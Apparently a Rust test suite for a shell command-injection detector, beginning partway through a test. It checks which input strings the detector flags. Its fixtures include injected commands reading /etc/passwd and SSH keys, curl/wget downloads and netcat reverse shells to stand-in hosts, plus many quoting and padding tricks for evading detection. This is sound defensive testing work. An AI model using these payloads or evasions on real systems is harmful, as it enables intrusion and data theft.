            "Order 42\n\n\nid: 7",
            "Room 101\n\ncat litter",
            "Release 1.2\n\n\nls output below",
            "build 7 \nwhoami returned root",
            "version 2\n\ncurl: (7) Failed to connect",
            "Version 2.0     \n\n\n\n\n\n\n\n\n\nls output below",
            "id=42\n\n\n\n\n\n\n\n\n\ncat litter",
            "x=1.5\n          echo works",
        ] {
            assert!(rule_of("", body).is_none(), "multi-line text must not fire: {body:?}");
        }
    }

    /// A shell skips any number of blanks after a separator and between a
    /// command and its argument, and reads a no-break space or vertical tab in
    /// front of a separator as part of the word before it.
    #[test]
    fn unbounded_blanks_around_the_separator_are_detected() {
        for body in [
            "192.0.2.1;      id",
            "192.0.2.1;      uname -a",
            "192.0.2.1&&      whoami",
            "192.0.2.1;     'whoami'",
            "192.0.2.1;\"uname\"      -a",
            "192.0.2.1\u{a0};id",
            "192.0.2.1\x0b;whoami",
            "192.0.2.1\u{3000}&&uname",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "command behind padding must fire: {body:?}"
            );
        }
    }

    /// A separator in front of a line break, blanks other than a line break
    /// around it, and blanks after the command.
    #[test]
    fn separator_before_a_line_break_is_detected() {
        for body in [
            "192.0.2.1;\nid",
            "192.0.2.1;\n\n\nid",
            "192.0.2.1&&\nwhoami",
            "192.0.2.1|\nid",
            "192.0.2.1 ;\r\n  id",
            "=;\nid",
            "192.0.2.1;\u{a0}\nuname -a",
            "192.0.2.1;\n\tid",
            "192.0.2.1\u{a0}\nid",
            "192.0.2.1\u{2003}\nwhoami",
            "192.0.2.1\n      id     -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "command on the line after a separator must fire: {body:?}"
            );
        }
    }

    /// A CR among the blanks in front of a separator that ends the line, which
    /// a shell reads as part of the blank run (the B55 follow-up ruling).
    #[test]
    fn cr_in_front_of_a_separator_before_a_line_break_is_detected() {
        for body in [
            "192.0.2.1\r;\nid",
            "192.0.2.1 \r\r &&\n  cat -n notes",
            "192.0.2.1\r\u{a0}|\r\nwhoami",
            "x=\r||\nid",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "command on the line after a CR and a separator must fire: {body:?}"
            );
        }
        for body in ["line one\r;\nid", "Total: 5\r;\ncat"] {
            assert_eq!(rule_of("", body), None, "{body:?}");
        }
    }

    /// French typography, padded CSV, multi-line lists and positional
    /// parameters in text.
    #[test]
    fn padded_text_lists_and_placeholders_stay_clean() {
        for body in [
            "Bonjour\u{a0}; cat est un chat",
            "note=voir\u{a0};\u{a0}id",
            r#"{"rows":"1    ; cat    ; dog"}"#,
            "col1    ;    col2\n1    ;    id\n",
            "sku=A-100   ; rm 3",
            "x ;cat 5",
            "Item 3      ;   nc 1 2",
            "pets=dog;\ncat;\nfish",
            "Allergies:peanuts;\ncat\n",
            "a=b;\n\nid\n",
            "x=1;\nid = 5",
            "replace with $1foo and $2bar",
            "total=$100;id=5",
            r"s/(\w+)/$1x/g",
        ] {
            assert!(rule_of("", body).is_none(), "text must not fire: {body:?}");
        }
    }

    /// An expansion that expands to nothing splits a word as quotes do.
    #[test]
    fn empty_expansion_split_commands_are_detected() {
        for body in [
            "192.0.2.1;w$@hoami",
            "192.0.2.1;w$*hoami",
            "192.0.2.1;who$()ami",
            "192.0.2.1;who${}ami",
            "192.0.2.1;wh$'o'ami",
            "192.0.2.1;$'whoami'",
            "192.0.2.1;w``hoami",
            "192.0.2.1;w$1hoami",
            "192.0.2.1;w$9hoami",
            // At the start of the word, and in a run of expansions.
            "192.0.2.1;$1whoami",
            "192.0.2.1;$9uname -a",
            "192.0.2.1;w$1$2hoami",
            "192.0.2.1;w$@$1hoami",
            "192.0.2.1;u$1$2name -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "expansion-split command must fire: {body:?}"
            );
        }
    }

    #[test]
    fn empty_expansions_are_removed() {
        for (value, expected) in [
            (";w$@hoami", ";whoami"),
            (";w$*hoami", ";whoami"),
            (";who$()ami", ";whoami"),
            (";who${}ami", ";whoami"),
            (";wh$'o'ami", ";whoami"),
            (";$'whoami'", ";'whoami'"),
            (";w``hoami", ";whoami"),
            (";w$1hoami", ";whoami"),
            (";wh$9oami", ";whoami"),
            (";$1whoami", ";whoami"),
            (";w$1$2hoami", ";whoami"),
            (";w$@$1hoami", ";whoami"),
            ("$1abc", "abc"),
            // `$10` is `$1` followed by `0` to a shell.
            ("Price: $5; total $10", "Price: ; total 0"),
            ("é$@ü", "éü"),
            // `$1`-`$9` is dropped wherever it is not followed by `.` or `,`:
            // as its own word, before a separator or a quote, at the end.
            ("cost=$1;id=7", "cost=;id=7"),
            ("Price: $5; total", "Price: ; total"),
            ("abc$1", "abc"),
            ("Use $1 and $2 here", "Use  and  here"),
            ("cost: $5", "cost: "),
        ] {
            assert_eq!(without_shell_quoting(value).as_deref(), Some(expected), "{value:?}");
        }
        // Nothing to remove: no expansion, a non-empty one, or a backtick pair
        // that does not sit between two word characters (a code fence).
        for value in [
            "$HOME/x",
            "$(id)",
            "a ``b`` c",
            r#"{"md":"```sh\nls -la\n```"}"#,
            // `$0` is the shell's name; a positional parameter followed by
            // `.` or `,` is a price.
            ";w$0hoami",
            ";$0whoami",
            "$1.50 each",
            "$1,000",
        ] {
            assert_eq!(without_empty_expansions(value).as_deref(), None, "{value:?}");
        }
        assert!(
            rule_of("", r#"{"md":"```bash\nls -la\n```"}"#).is_none(),
            "a Markdown code fence must not fire"
        );
    }

    /// `$!`, `${N}` and its special forms, `$1`-`$9` as a word of their own,
    /// line continuations and empty quote pairs next to a word all expand to
    /// nothing in `sh -c '…'`.
    #[test]
    fn shell_empty_forms_are_removed() {
        for (value, expected) in [
            (";w$!hoami", ";whoami"),
            (";$!id", ";id"),
            (";${1}whoami", ";whoami"),
            (";w${10}hoami", ";whoami"),
            (";w${123456}hoami", ";whoami"),
            (";w${@}hoami", ";whoami"),
            (";w${*}hoami", ";whoami"),
            (";w${!}hoami", ";whoami"),
            (";$1 id", "; id"),
            (";$1;id", ";;id"),
            (";$9\tid", ";\tid"),
            (";$1", ";"),
            // The quote pair the expansion leaves behind goes too.
            (";\"$1\"id", ";id"),
            (";\"$@\"whoami", ";whoami"),
            (";\"\"id", ";id"),
            (";''id", ";id"),
            ("a\"\"b", "ab"),
            ("w'h'o\"\"ami", "whoami"),
            // A backslash-newline joins the lines.
            (";\\\nid", ";id"),
            ("\\\n;id", ";id"),
            (";w\\\nhoami", ";whoami"),
            (";i\\\nd -a", ";id -a"),
            ("é;w\\\nh''oami ü", "é;whoami ü"),
        ] {
            assert_eq!(without_shell_quoting(value).as_deref(), Some(expected), "{value:?}");
        }
        for value in [
            // `${N}` with a leading zero, more than six digits, or a special
            // parameter followed by digits is not an empty expansion here.
            ";w${0}hoami",
            ";w${01}hoami",
            ";w${1234567}hoami",
            ";w${@1}hoami",
            ";w${x}hoami",
            // An empty pair with no word byte next to it.
            "Use \"\" for empty",
            "\"\",\"\"",
            "x = '' ;",
            // A backslash not followed by a line feed.
            "C:\\dir\r\nnext",
        ] {
            assert_eq!(without_shell_quoting(value).as_deref(), None, "{value:?}");
        }
    }

    /// The joins and the quote removal of [`without_split_quotes`] run in one
    /// scan; the result is the same as running the joins over the whole value
    /// first and the quote removal over what they leave.
    #[test]
    fn one_scan_equals_joins_then_quote_removal() {
        /// The joins alone: backslash-newline, and an empty pair next to a
        /// word byte (in the text before any join).
        fn joined(value: &str) -> String {
            let bytes = value.as_bytes();
            let word_at = |k: Option<usize>| k.and_then(|k| bytes.get(k)).copied().is_some_and(is_shell_word);
            let mut drop = Vec::new();
            let mut at = 0;
            while let Some(&b) = bytes.get(at) {
                let len = match (b, bytes.get(at + 1)) {
                    (b'\\', Some(b'\n')) => 2,
                    (b'"', Some(b'"')) | (b'\'', Some(b'\''))
                        if word_at(at.checked_sub(1)) || word_at(Some(at + 2)) =>
                    {
                        2
                    }
                    _ => 0,
                };
                drop.extend(at..at + len);
                at += len.max(1);
            }
            without_offsets(value, &drop)
        }
        /// Quote removal alone, a word at a time, as before the joins.
        fn unquoted(value: &str) -> String {
            let bytes = value.as_bytes();
            let mut drop = Vec::new();
            let mut offset = 0;
            for word in bytes.split(|&b| !(is_shell_word(b) || is_shell_quoting(b))) {
                let word: Vec<(usize, u8)> = word.iter().enumerate().map(|(k, &b)| (offset + k, b)).collect();
                split_quoting(&word, &mut Vec::new(), &mut drop);
                offset += word.len() + 1;
            }
            without_offsets(value, &drop)
        }

        let alphabet = ["w", "h", "o", "1", "_", "\\", "\n", "\"", "'", "^", ";", " ", "é"];
        let mut seed = 0x0B55_B000_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % 1024).unwrap() % below
        };
        for _ in 0..50_000 {
            let len = next(13);
            let value: String = (0..len)
                .filter_map(|_| alphabet.get(next(alphabet.len())).copied())
                .collect();
            let reference = unquoted(&joined(&value));
            let fused = without_split_quotes(&value).unwrap_or_else(|| value.clone());
            assert_eq!(fused, reference, "{value:?}");
        }
    }

    /// Shape 7's gate admits every value the pattern can match: each member of
    /// `[^\S \t\n]`, and each invisible non-blank (g) takes, is a CR, VT or
    /// FF, another ASCII control but a tab or line feed, or a non-ASCII
    /// character.
    #[test]
    fn padded_separator_gate_admits_every_blank_of_shape_7() {
        let blank = Regex::new(r"\A[^\S \t\n]\z").unwrap();
        for b in 0..0x80_u8 {
            let c = char::from(b);
            let value = format!("=1{c}|id");
            if blank.is_match(c.encode_utf8(&mut [0; 4])) || c.is_control() && !c.is_whitespace() {
                assert!(Rce001::may_hold_a_padded_separator(&value), "ASCII blank {b:#04x}");
            }
        }
        for value in [
            "1\r;id",
            "1\x0b;id",
            "1\x0c|id",
            "1\u{a0}&&id",
            "1\u{3000}`id`",
            "1\u{1}|id",
            "1\u{7f}|id",
            "1\u{200b}|id",
        ] {
            assert!(Rce001::may_hold_a_padded_separator(value), "{value:?}");
        }
        // No separator, or no such blank.
        for value in ["1\r\nid", "1\u{a0}id", "1 ;id", "1\t&&id", "1\n|id"] {
            assert!(!Rce001::may_hold_a_padded_separator(value), "{value:?}");
        }
    }

    /// A bare CR in front of the separator: a shell reads it as part of the
    /// word before the separator, then runs the command.
    #[test]
    fn cr_before_the_separator_is_detected() {
        for body in [
            "192.0.2.1\r;id",
            "192.0.2.1\r&&id",
            "192.0.2.1\r||id",
            "192.0.2.1\r`id`",
            "192.0.2.1\r|id",
            "192.0.2.1\r; id",
            "192.0.2.1\r;id -a",
            "192.0.2.1\r;cat -n x",
            "192.0.2.1\r\r;cat -n x",
            "192.0.2.1\r;chmod -x x",
            "192.0.2.1\r&& uname -a",
            "192.0.2.1\r&&'whoami'",
            "192.0.2.1\r;whoami",
            "example.invalid\r;id",
            "host\r;id",
            "host\r; id",
            "192.0.2.1\r;\nid",
            "192.0.2.1\r&\nid",
            "192.0.2.1\r \t;id",
            "192.0.2.1 \r;id",
            "x=1\r;id",
            "{\"h\":\"192.0.2.1\r;id\"}",
        ] {
            assert_eq!(rule_of("", body).as_deref(), Some("RCE-001"), "{body:?}");
        }
        // RCE-007 lists `echo` and takes the CR in front of `&&` itself.
        assert_eq!(rule_of("", "192.0.2.1\r&& echo x").as_deref(), Some("RCE-007"));
    }

    /// A Unicode blank, VT or FF in front of the separator behind a value-like
    /// head, then blanks after the separator or a pipe.
    #[test]
    fn unicode_blank_before_the_separator_behind_a_value_is_detected() {
        for body in [
            "192.0.2.1\u{a0}; id",
            "192.0.2.1\u{a0};\tid",
            "192.0.2.1\u{a0}&& id",
            "192.0.2.1\x0b; id",
            "192.0.2.1\x0c| id",
            "192.0.2.1\u{3000}&& id",
            "192.0.2.1\u{202f};  id",
            "192.0.2.1\u{a0}|id",
            "192.0.2.1\u{a0}| id",
            "192.0.2.1\u{a0}|whoami",
            "192.0.2.1\t\u{a0};id",
            "192.0.2.1\u{a0}\t;id",
            "192.0.2.1\u{a0} ;id",
            "192.0.2.1 \u{a0};id",
            "example.invalid\u{a0}; id",
            "x=192.0.2.1\u{a0}; id -a",
            "/srv/app\u{a0}; uname -a",
        ] {
            assert_eq!(rule_of("", body).as_deref(), Some("RCE-001"), "{body:?}");
        }
    }

    /// The shell-empty forms and line continuations, through the copy.
    #[test]
    fn shell_empty_forms_and_continuations_are_detected() {
        for body in [
            "192.0.2.1;$1 id",
            "192.0.2.1;$1   id",
            "192.0.2.1;$9\tid",
            "192.0.2.1;$1 whoami",
            "192.0.2.1;$1;id",
            "192.0.2.1&&$1 id",
            "192.0.2.1;w$!hoami",
            "192.0.2.1;$!id",
            "192.0.2.1;\"$1\"id",
            "192.0.2.1;\"$1\"whoami",
            "192.0.2.1;\"$@\"id",
            "192.0.2.1;\"\"id",
            "192.0.2.1;''id",
            "192.0.2.1;\"\"whoami",
            "192.0.2.1;${1}whoami",
            "192.0.2.1;w${1}hoami",
            "192.0.2.1;w${10}hoami",
            "192.0.2.1;\\\nid",
            "192.0.2.1\\\n;id",
            "192.0.2.1;w\\\nhoami",
            "192.0.2.1;i\\\nd -a",
        ] {
            assert_eq!(rule_of("", body).as_deref(), Some("RCE-001"), "{body:?}");
        }
    }

    /// CRLF text, French typography with a word head, and text that holds the
    /// shell-empty forms without an injection.
    #[test]
    fn crlf_text_and_shell_empty_lookalikes_stay_clean() {
        for body in [
            "Hello world;\r\nid card attached\r\n",
            "Line one\r\n; id est\r\n",
            "a;b\r\n;id\r\n",
            "total=42\r\n;id\r\n",
            "x=1\r\n&& echo\r\n",
            "v1.2\r\n\r\n; cat\r\n",
            "Total: 5;\r\nid: 7\r\n",
            "\"x\";\"id\"\r\n\"1\";\"cat\"\r\n",
            "item 1 | id\r\nitem 2 | ls\r\n",
            "1|2\r\n|id|\r\n",
            "--b\r\nContent-Disposition: form-data; name=\"id\"\r\n\r\nid\r\n--b--\r\n",
            "Bonjour\u{a0}; cat est un chat",
            "Price $5 each",
            "cost $1; id=7",
            "Pay $1 id card",
            "$1,000;id=4",
            r#"{"q":"$1 cat"}"#,
            "$1 ls",
            "x=\"\"; id=1",
            "./configure \\\n  --prefix=/usr \\\n  && make\n",
            "docker run \\\n  --rm \\\n  example/x:1 id\n",
            "a\\\n;b",
            "die \"open: $!\";",
            "val=$!;id=9",
            "echo \"$1\" | cut -d, -f1",
            "sed -e \"s/a/$1/\" ; id=3",
        ] {
            assert!(rule_of("", body).is_none(), "text must not fire: {body:?}");
        }
    }

    /// RCE-002 runs outside the set, yet reports ahead of every higher rule
    /// and behind RCE-001, as it did in the set.
    #[test]
    fn command_substitution_keeps_its_place_in_the_rule_order() {
        let check = RceCheck::new();
        let rule = |value: &str| check.scan_target("body", value).and_then(|d| d.rule_id);
        assert_eq!(rule("$(id)").as_deref(), Some("RCE-002"));
        assert_eq!(rule("x=$(cat /etc/passwd)").as_deref(), Some("RCE-002"));
        assert_eq!(rule("1;id $(x)").as_deref(), Some("RCE-001"));
        assert_eq!(rule("x=/etc/passwd").as_deref(), Some("RCE-004"));
        assert_eq!(check.matched_rules("1;id $(x)"), [0, 1]);
        assert_eq!(check.matched_rules("x=$(cat /etc/passwd)"), [1, 3]);
    }

    /// The shape 8 and 9 matcher, built once.
    fn head() -> &'static MultiTokenHead {
        &RCE_001_MATCHERS.as_ref().unwrap().head
    }

    /// Shape 14 (B115): a command with a command-like argument behind a
    /// chain run after any head, or a pipe after an anchored head, with or
    /// without blanks in front of the run, behind any prefixes.
    #[test]
    fn shape_14_reads_a_command_with_an_argument_behind_a_padded_separator() {
        for value in [
            "127.0.0.1 ; cat /etc/passwd",
            "127.0.0.1\t&& id -u",
            "127.0.0.1 || ls -la",
            "x  ;  rm -rf /tmp/x",
            "ping server ; cat .env",
            "ping server ; cat ../x",
            "a b ; cat ~/.ssh/id_rsa",
            "a b ; ls ~",
            "a ; curl evil.example.com",
            "a ; php shell.php",
            "a ; nc 10.0.0.1 4444",
            "a ; nc -v 10.0.0.1:4444",
            "a\u{a0};cat /etc/passwd",
            "a\u{200b} ; cat /etc/passwd",
            "127.0.0.1 | cat /etc/passwd",
            "x=a b | cat /etc/passwd",
            "https://example.com/x | cat /etc/passwd",
            "a ; sudo -u root cat /etc/shadow",
            "a ; env x=1 timeout 5 rm -rf /",
            "a ; FOO=1 exec ~root",
            "a ; env exec -e x",
            "a ; su -c 'cat /etc/passwd'",
            "a ; (cat /etc/passwd)",
            "a ; if cat /etc/passwd",
            "a ; do ls -la",
        ] {
            assert!(head().matches(value), "{value:?}");
            assert!(head().padded_separator_matches(value), "{value:?}");
        }
        for value in [
            // Prose and code with blank-padded separators.
            "e.g. ; cat file.",
            "Check the report ; id numbers are listed",
            "Le chat ; le ls & le ticket sont dans le cat.",
            "cat = system ; free(cat) ; return system ;",
            "SELECT ls, dir FROM sessions WHERE id = 4 ; SELECT id FROM orders",
        ] {
            assert!(!head().padded_separator_matches(value), "{value:?}");
        }
    }

    /// The argument tail as section 3.3 of the B115 design writes it, with
    /// its name sets spelled out.
    #[test]
    fn the_argument_tail_is_the_designed_one() {
        let names = "whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh\
                     |cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64\
                     |chown|dd|shred|netcat";
        let network = "curl|wget|nc|ncat|netcat|nmap";
        let end = r#"(?:$|[\s;|&`"'<>)\\])"#;
        let designed = format!(
            r"\A(?:{names})[ \t]+(?:(?:[^\s;|&`]{{1,40}}[ \t]+)?(?:[-+]{{1,2}}[A-Za-z0-9]|[^\s;|&`]{{0,40}}/)|\.{{1,2}}[A-Za-z0-9_/]|~(?:$|[\s/A-Za-z0-9_])|[A-Za-z0-9_-]{{1,63}}(?:\.[A-Za-z0-9_-]{{1,63}}){{0,8}}\.[A-Za-z][A-Za-z0-9_-]{{0,62}}(?::[0-9]{{1,5}})?{end})|\A(?:{network})[ \t]+(?:[^\s;|&`]{{1,40}}[ \t]+)?[0-9]{{1,3}}(?:\.[0-9]{{1,3}}){{3}}(?::[0-9]{{1,5}})?{end}"
        );
        assert_eq!(RCE_001_ARGUMENT_TAIL, designed);
    }

    /// Comma-list rule 4 (B115): a whole command written as one brace term
    /// counts when an alternative is empty, its name is one of branch (a)'s,
    /// or its other alternatives are an argument shape 14 asks.
    #[test]
    fn a_command_written_as_one_brace_term_is_detected() {
        for value in [
            "127.0.0.1;{cat,/etc/passwd}",
            "127.0.0.1;{ls,-la}",
            "127.0.0.1;{whoami,x}",
            "127.0.0.1;{id,,}",
            "127.0.0.1|{cat,/etc/passwd}",
            "127.0.0.1\n{cat,/etc/passwd}",
            "127.0.0.1;env {cat,/etc/passwd}",
            "127.0.0.1;c{a,x}t /etc/passwd",
            "127.0.0.1;{c,x}at",
        ] {
            assert!(head().matches(value), "{value:?}");
        }
        for value in [
            "127.0.0.1;{id,name,email}",
            "127.0.0.1;{cat,dog}",
            "127.0.0.1;{echo,x}",
            "127.0.0.1;{id}",
            "127.0.0.1;{x,y}",
        ] {
            assert!(!head().matches(value), "{value:?}");
        }
    }

    /// Shape 8 (h1): a glued `;`, `&`, `&&`, `||` or backtick behind any head,
    /// then a command that ends the value or carries a flag or path, or a
    /// whole quoted word.
    #[test]
    fn command_behind_a_glued_separator_and_any_head_is_detected() {
        for value in [
            "a b;id",
            "8.8.8.8 -c 1;id",
            "ping -c 1 example.com;id",
            "a b&&id",
            "a b||id",
            "a b&id",
            "a b`id`",
            "a b; id",
            "a b;\tid   ",
            "a b;id;",
            "a b;id&x=1",
            "{\"host\":\"a b;id\"}",
            "<h>a b;id</h>",
            "a b;id\nmore",
            "a b;uname -a",
            "a b;ls -la",
            "a b;id -u",
            "a b;echo -n x",
            "a b;ls /",
            "a b;rm -rf /",
            "a b;wget http://evil.example/x",
            "a b;curl evil.example/s",
            "a b;nc -e /bin/sh x",
            "a b;'whoami'",
            "a b;'curl' http://evil.tld/x",
            "\"quoted head\";id",
            "x&y&&id",
        ] {
            assert!(head().chain_matches(value), "shape 8 (h1) must match {value:?}");
            assert!(head().matches(value), "shape 8 must match {value:?}");
        }
    }

    /// Shape 8 (h1) keeps RCE-001's limits: an ordinary word after the
    /// command, a padded separator, a separator glued to another, a `|`
    /// after the command, and the `;` of a character reference.
    #[test]
    fn prose_and_padded_separators_stay_clean_in_the_chain_branch() {
        for value in [
            "rm is a Unix command; echo prints text",
            "It is a classic example; id est, a model case",
            "The server is down; curl returns 503",
            "I have a dog; cat and dog are friends",
            "Total: 5 items; ls output below",
            "Please restart the service; then check the logs",
            "a b ;id",
            "name    ;    id",
            "cd /tmp && rm -rf build",
            "x=1\r\n&& echo\r\n",
            "cost=$1;id=7",
            "sid=abc123; id=42; path=/",
            "a b;id|name",
            "a b;ids",
            "a b;id.txt",
            "{&quot;id&quot;:5}",
            "<td>User&nbsp;id&nbsp;</td>",
            "Tom&nbsp;cat",
            "a b;\"tool\";\"curl\"",
            "x;'whoami' is a command",
            "a b;\nid",
            "rock & roll",
            "5 && 6",
            "R&D",
        ] {
            assert!(!head().chain_matches(value), "shape 8 (h1) must not match {value:?}");
        }
    }

    /// Shape 8 (h2) and (h3): a lone pipe or a line break behind two or more
    /// words that start at the value.
    #[test]
    fn pipe_and_line_break_behind_two_words_are_detected() {
        for value in [
            "a b|id",
            "a b|whoami",
            "host=a b|id",
            "{\"host\":\"a b|id\"}",
            "8.8.8.8 -c 1|id",
            "a b|cat /etc/hosts",
            "a b|base64 -d",
            "a b|'cat' /etc/hosts",
            " a b|id",
        ] {
            assert!(head().pipe_matches(value), "shape 8 (h2) must match {value:?}");
        }
        for value in [
            "a b\nid",
            "a b\r\nid",
            "a b \nid",
            "a b\n\n  id\n",
            "host=a b\nid&x=1",
            "{\"host\":\"a b\nid\"}",
            "a b\nwhoami",
            "a b\n'uname' -a",
        ] {
            assert!(head().line_matches(value), "shape 8 (h3) must match {value:?}");
        }
    }

    /// A single word in front of the pipe or the break, a head that does not
    /// start at the value, or a command that does not end it stays clean.
    #[test]
    fn field_lists_and_multi_line_text_stay_clean_in_the_pipe_and_line_branches() {
        for value in [
            "sort=name|id",
            "x|id",
            "{\"shells\":\"sh|bash|zsh\"}",
            "{\"filter\":\"user type|id|name\"}",
            "name | id | email",
            "a b |id",
            "Home|About us|id",
            "Status: done|id 42 closed",
            "a b||id",
        ] {
            assert!(!head().pipe_matches(value), "shape 8 (h2) must not match {value:?}");
        }
        for value in [
            "x\nid",
            "Skills:\npython\nruby\nperl",
            "Fields:\nfirst name\nid\nemail",
            "Hello there\ncat food is on sale",
            "Steps: cd /srv/app\nls -la\nthen open the page",
            "a b\n\u{a0}\nid",
            "line one\na b\nid",
            "a b;\nid",
        ] {
            assert!(!head().line_matches(value), "shape 8 (h3) must not match {value:?}");
        }
    }

    /// Shape 9: a command word split by shell quoting behind any separator,
    /// with no head and no argument asked for.
    #[test]
    fn split_command_word_behind_any_separator_is_detected() {
        for value in [
            "a b;n'c' evil 9001",
            "a b;w'h'oami",
            "a b|w'h'oami",
            "x -c1&&w\"h\"oami",
            "a b ;e'c'ho pwned",
            "a b\n  c'a't x",
            "a b;who$()ami",
            "a b;\"$1\"id",
            "a b;i''d",
            "{\"cmd\":\"a;wh\\\"o\\\"ami x\"}",
            "a b;p'y'thon3 x",
            // B55b review P3-1: the char behind the joined name may be a pipe,
            // an `=` or a `-`.
            "192.0.2.1;i'd'$1|x",
            "192.0.2.1;w'h'oami$1|x",
            "192.0.2.1\u{a0};i'd'$1|x",
            "192.0.2.1;i'd'$1=",
            "192.0.2.1;i'd'$1-x",
            "x;i'd'|x",
        ] {
            assert!(head().split_matches(value), "shape 9 must match {value:?}");
        }
        for value in [
            "ok; i'd say yes",
            "a b;'whoami' is a command",
            "\"name\";\"id\"",
            "a b;w'h'oami'",
            "a b;w'h'oami.txt",
            "a b;w'h'oamix",
            "It's O'Brien's turn; echo the results",
            "a b;$1 id",
            "x;rock'n'roll",
            "x;i'd'_x",
            "x;w'h'oami.sh",
            "val=$!;id=9",
            "sed -e \"s/a/$1/\" ; id=3",
            "x;id|y",
        ] {
            assert!(!head().split_matches(value), "shape 9 must not match {value:?}");
        }
    }

    /// Shape 10 (B109): a disguised command word behind the prefixes a shell
    /// reads in front of a command, and a command word quoted whole behind a
    /// glued separator.
    #[test]
    fn a_disguised_command_word_behind_prefixes_is_detected() {
        for value in [
            "127.0.0.1;(c'u'rl evil.example/x -o /tmp/x)",
            "127.0.0.1;(w'g'et evil.example/x)",
            "127.0.0.1;x=1 c'u'rl evil.example/x -o x",
            "127.0.0.1;(w'h'oami)",
            "127.0.0.1;{ c'u'rl evil.example/x -o x;}",
            "127.0.0.1;time w'g'et evil.example/x",
            "127.0.0.1;! w'g'et evil.example/x",
            "127.0.0.1;>x c'u'rl evil.example/x -o x",
            "127.0.0.1;2>/dev/null w'h'oami",
            "127.0.0.1;exec w'h'oami",
            "127.0.0.1;env w'h'oami",
            "127.0.0.1;nohup w'g'et evil.example/x",
            "127.0.0.1;command i'd'",
            "127.0.0.1;builtin e'c'ho pwned",
            "127.0.0.1;(time x=1 c'u'rl evil.example/x)",
            "127.0.0.1;{ env w'g'et evil.example/x;}",
            "127.0.0.1;! \\id",
            "127.0.0.1;>x $'\\x77'hoami",
            "127.0.0.1;env -i PATH=/bin w'h'oami",
            "127.0.0.1;exec -a x w'h'oami",
            "127.0.0.1;2>&1 >>x <y w'h'oami",
            "127.0.0.1;x='a;b c' w'h'oami",
            "127.0.0.1;( { ( time i'd';);})",
            "127.0.0.1;{ { { w'h'oami;};};}",
            "127.0.0.1|(i'd')",
            "127.0.0.1&&(i'd')",
            "127.0.0.1 ;(w'h'oami)",
            "127.0.0.1\n(w'h'oami)",
            "127.0.0.1`(w'h'oami)`",
            "127.0.0.1;(\"w\"hoami)",
            "127.0.0.1;(w$@hoami)",
            "127.0.0.1;(c\\u\\r\\l evil.example)",
            "a b;\\w'h'oami",
            "a b;\\id",
            "x;\\id -u",
            "127.0.0.1;\\nc evil.example 4444",
            "127.0.0.1;\\ncat /tmp/x",
            "127.0.0.1;\\rm -rf /tmp/x",
            "127.0.0.1;\\nc",
            "{\"q\":\"x;\\id\"}",
            "a b;$'\\x77'hoami",
            "a b;$'\\151\\144'",
            "a b;$'\\u0077'hoami",
            "a b;w\\\nhoami",
            "{\"q\":\"a b;(w'h'oami)\"}",
            // A command word quoted whole behind a glued separator.
            "a b;'id'",
            "a b;\"id\"",
            "a b;$'id'",
            "127.0.0.1;'id'",
            "127.0.0.1&&'whoami'",
            "x;'curl' http://evil.example/x",
            "x;(\"id\")",
            "{\"q\":\"a b;'id'\"}",
            // Prefixes at any count and length.
            "a;x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 w'h'oami",
            "a;{fd}>/dev/null w'h'oami",
        ] {
            assert!(head().prefixed_matches(value), "shape 10 must match {value:?}");
        }
        for value in [
            // A prefix word or a group in prose, with no disguised word.
            "ok; time is money",
            "ok; env vars are set; command line too",
            "a;(see above)",
            "a; ! important",
            "x;{ \"a\": 1 }",
            "f(x) = (a+b)*(c-d); g = {x | x > 0}",
            "ok; i'd say yes",
            "a;(i'd say yes)",
            "a; x=1 y=2 z=3",
            "a;(w'h'oami.txt)",
            "a;(i'd'_x)",
            "a; nohup is a command; exec runs one",
            "Use `time cmd` and `env -i cmd`",
            // A command word quoted whole that a list or code holds.
            "\"name\";\"id\"",
            "'name';'id'",
            "a b;'id' is a column",
            "x;'a'|'id'",
            "opts.shell || 'sh'",
            "spawn(opts.shell||'sh')",
            "a\n'id'",
            "&quot;'id'",
            "name;\"id\";\"cat\" food",
            "name;'id'\nann;'7'",
            "a;'id';b",
            // Backslash escapes a regular expression, TeX or JSON writes.
            "^(\\d{4}|\\d\\d)$",
            "(\\d|\\d\\d|1\\d\\d)",
            "\\int f;\\dd x",
            "{\"code\":\"int a = 1;\\nc = a + 2;\"}",
            "{\"list\":\"dog;\\ncat;\\nfish\"}",
            "{\"l\":\"a;\\nb;\\nc\"}",
            "{\"s\":\"x;\\rm\"}",
            "a b ;\\id",
            // A line continuation separates nothing.
            "x\\\n'id'",
            // Many prefixes, and an ordinary word behind them.
            "a;x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 x=1 hello",
        ] {
            assert!(!head().prefixed_matches(value), "shape 10 must not match {value:?}");
        }
    }

    /// Shape 11 (B111): shape 8's command written plainly behind the prefixes
    /// a shell reads in front of a command, behind each of shape 8's
    /// separators and heads.
    #[test]
    fn shape_8s_command_behind_prefixes_is_detected() {
        for value in [
            "127.0.0.1;x=1 id",
            "127.0.0.1;time id",
            "127.0.0.1;(id)",
            "127.0.0.1;! id",
            "127.0.0.1;>x id",
            "127.0.0.1;x=1 id -u",
            "127.0.0.1;(id -u)",
            "127.0.0.1;time curl http://evil.example/x",
            "127.0.0.1;(curl http://evil.example/x)",
            "127.0.0.1;x=1 curl http://evil.example/x",
            "127.0.0.1;( ( (uname) ) )",
            "127.0.0.1;(id);x",
            "127.0.0.1;(id)&",
            "{\"q\":\"127.0.0.1;(id)\"}",
            "127.0.0.1;{ id; }",
            "127.0.0.1;! cat /etc/passwd",
            "127.0.0.1;PATH=/bin id -u",
            "127.0.0.1;x='a b' nc -e /bin/sh evil.example 4444",
            "127.0.0.1;2>/dev/null cat /etc/passwd",
            "127.0.0.1;exec id",
            "127.0.0.1;env -i id",
            "127.0.0.1;nohup wget http://evil.example/x",
            "127.0.0.1;command cat /etc/passwd",
            "127.0.0.1;command -p id",
